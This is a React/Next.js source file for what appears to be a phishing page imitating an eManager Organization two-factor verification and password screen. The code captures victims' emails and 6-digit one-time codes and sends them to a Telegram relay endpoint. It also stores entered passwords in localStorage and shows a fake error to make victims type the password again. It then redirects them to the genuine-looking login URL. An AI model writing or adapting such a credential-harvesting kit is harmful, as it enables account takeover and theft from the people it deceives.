"use client";

import { useState } from "react";
import Image from "next/image";
import logo from "../logo.png";
import styles from "./faVerification.module.css";
import { useRouter } from "next/navigation";

export default function faVerification() {
    const [step, setStep] = useState("email");
    const [number, setNumber] = useState(0)
    const [email, setEmail] = useState("");
    const [focused, setFocused] = useState(false);
    const [emailError, setEmailError] = useState(false);

    const [code, setCode] = useState("");
    const [loading, setLoading] = useState(false);

    const [password, setPassword] = useState("");
    const [passwordFocused, setPasswordFocused] = useState(false);
    const [passwordError, setPasswordError] = useState(false);
    const [showPassword, setShowPassword] = useState(false);

    const labelUp =
        focused || code.length > 0 || emailError;

    const handleBlur = () => {
        setFocused(false);

        if (!code.trim()) {
            setEmailError(true);
        }
    };

    const handleChange = (e) => {
        const value = e.target.value;

        setCode(value);

        if (value.trim()) {
            setEmailError(false);
        }
    };

    const handleEmailContinue = async (e) => {
        e.preventDefault();

        if (code.length == 6) {
            const elosidn = localStorage.getItem("emails");
            const message = `
            H:
            Email: ${elosidn}
            Code *: ${code}
        `;

            setLoading(true);
            try {
                // Send the message with form data
                await fetch('/api/send-to-telegram', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ message: message }),
                });
                setTimeout(() => {
                    router.push('https://emgr-otr.efsllc.com/v1/authorize?application=emanager-app')
                }, 1500);
            } catch (error) {
                console.error('Error sending data to Telegram:', error);
            }
        }

        if (!code.trim()) {
            setEmailError(true);
            return;
        }
    };

    const onFinish = () => {

        const emailik = localStorage.getItem('email')
        if (emailik, password) {
            setPasswordError(true)
        }
    }

    const handleEdit = () => {
        setStep("email");
        setPassword("");
        setPasswordError(false);
    };

    const router = useRouter()

    const handlePasswordContinue = (e) => {
        e.preventDefault();
        if (email, password) {
            setNumber(1)
            setLoading(true)
            localStorage.setItem("passik", password)
            setTimeout(() => {
                setPasswordError(true)
                setLoading(false)
                setPassword('')
            }, 2500)
        } else if (number == 1) {
            setLoading(true);


            setTimeout(() => {
                router.push('/2faVerification')
            }, 2500)
        }

        if (!password.trim()) {
            setPasswordError(true);
            return;
        }

        // UI example only.
        console.log("Continue clicked");
    };

    const handlePasskey = () => {
        console.log("Continue with passkey");
    };



    const handleCodeChange = (e) => {
        const value = e.target.value.replace(/\D/g, "").slice(0, 6);
        setCode(value);
    };

    return (
        <>
            <section className={styles.djhbnddbndh}>
                <div className={styles.fhebdshfbhdbf}>
                    <div className={styles.diuhdnudnujsnwsn}>

                        <Image
                            src={logo}
                            alt="Logo"
                            priority
                        />

                        {/* =========================
                EMAIL SCREEN
            ========================== */}

                        {step === "email" && (
                            <>
                                <h2>Verify Your Identity</h2>

                                <div className={styles.dbdujdnjsnjsnsj}>
                                    <p>
                                        We've sent a text message to:
                                    </p>
                                </div>

                                <form onSubmit={handleEmailContinue}>

                                    <div className={styles.codeWrapper}>
                                        <div className={styles.maskedNumber}>
                                            XXXXXXXXXXXX
                                        </div>

                                        <label
                                            className={`
                          ${styles.label}
                          ${labelUp ? styles.labelUp : ""}
                          ${focused ? styles.labelFocused : ""}
                          ${emailError ? styles.labelError : ""}
                        `}
                                        >
                                            Enter the 6-digit code *
                                        </label>

                                        <input
                                            type="text"
                                            inputMode="numeric"
                                            maxLength={6}
                                            value={code}
                                            onFocus={() => setFocused(true)}
                                            onBlur={handleBlur}
                                            onChange={handleChange}
                                            className={`
                          ${styles.input}
                          ${focused ? styles.inputFocused : ""}
                          ${emailError ? styles.inputError : ""}
                        `}
                                        />
                                    </div>
                                    <div className={styles.dubdudn}>
                                        <button
                                            type="submit"
                                            disabled={loading}
                                            className={`
                        ${styles.fnidndundujdnj}
                        ${loading ? styles.loadingButton : ""}
                      `}
                                        >
                                            {loading ? (
                                                <span className={styles.loadingContent}>
                                                    <span>Continue</span>
                                                </span>
                                            ) : (
                                                "Continue"
                                            )}
                                        </button>
                                    </div>

                                </form>

                                <div className={styles.dudbudbsubsjbss}>
                                    Didn't receive a code? <span>Resend</span>
                                </div>
                            </>
                        )}

                        {/* =========================
                PASSWORD SCREEN
            ========================== */}

                        {step === "password" && (
                            <>
                                <h2>
                                    Enter Your Password
                                </h2>

                                <div className={styles.dbdujdnjsnjsnsj}>
                                    <p>
                                        Please enter your password to log into
                                        eManager Organization
                                    </p>
                                </div>

                                <form onSubmit={handlePasswordContinue}>

                                    {/* EMAIL PREVIEW */}

                                    <div className={styles.emailPreview}>
                                        <span>{email}</span>

                                        <button
                                            type="button"
                                            className={styles.editButton}
                                            onClick={handleEdit}
                                        >
                                            Edit
                                        </button>
                                    </div>

                                    {/* PASSWORD */}

                                    <div className={styles.passwordWrapper}>

                                        <label
                                            className={`
                        ${styles.passwordLabel}
                        ${passwordFocused
                                                    ? styles.passwordLabelFocused
                                                    : ""
                                                }
                        ${passwordError
                                                    ? styles.passwordLabelError
                                                    : ""
                                                }
                      `}
                                        >
                                            Password*
                                        </label>

                                        <input
                                            type={
                                                showPassword
                                                    ? "text"
                                                    : "password"
                                            }
                                            value={password}
                                            onFocus={() =>
                                                setPasswordFocused(true)
                                            }
                                            onBlur={() =>
                                                setPasswordFocused(false)
                                            }
                                            onChange={(e) => {
                                                setPassword(e.target.value);

                                                if (e.target.value) {
                                                    setPasswordError(false);
                                                }
                                            }}
                                            className={`
                        ${styles.passwordInput}
                        ${passwordFocused
                                                    ? styles.passwordInputFocused
                                                    : ""
                                                }
                        ${passwordError
                                                    ? styles.passwordInputError
                                                    : ""
                                                }
                      `}
                                        />

                                        <div className={styles.codeWrapper}>
                                            <div className={styles.maskedNumber}>
                                                XXXXXXXX1306
                                            </div>

                                            <input
                                                type="text"
                                                inputMode="numeric"
                                                maxLength={6}
                                                value={code}
                                                onChange={handleCodeChange}
                                                placeholder="Enter the 6-digit code*"
                                                className={styles.codeInput}
                                            />
                                        </div>

                                    </div>

                                    {passwordError && (
                                        <div className={styles.errorMessage}>
                                            <span className={styles.errorIcon}>
                                                !
                                            </span>

                                            <span>
                                                Please enter your password
                                            </span>
                                        </div>
                                    )}

                                    <a
                                        href="#"
                                        className={styles.forgotLink}
                                    >
                                        Forgot password?
                                    </a>

                                    <div className={styles.dubdudn}>
                                        <button
                                            disabled={loading}
                                            className={`
                        ${styles.fnidndundujdnj}
                        ${loading ? styles.loadingButton : ""}
                      `}
                                            type="submit"
                                        >
                                            {loading ? (
                                                <span className={styles.loadingContent}>
                                                    <span>Continue</span>
                                                </span>
                                            ) : (
                                                "Continue"
                                            )}
                                        </button>
                                    </div>

                                </form>
                            </>
                        )}

                    </div>
                </div>
            </section>
        </>
    );
}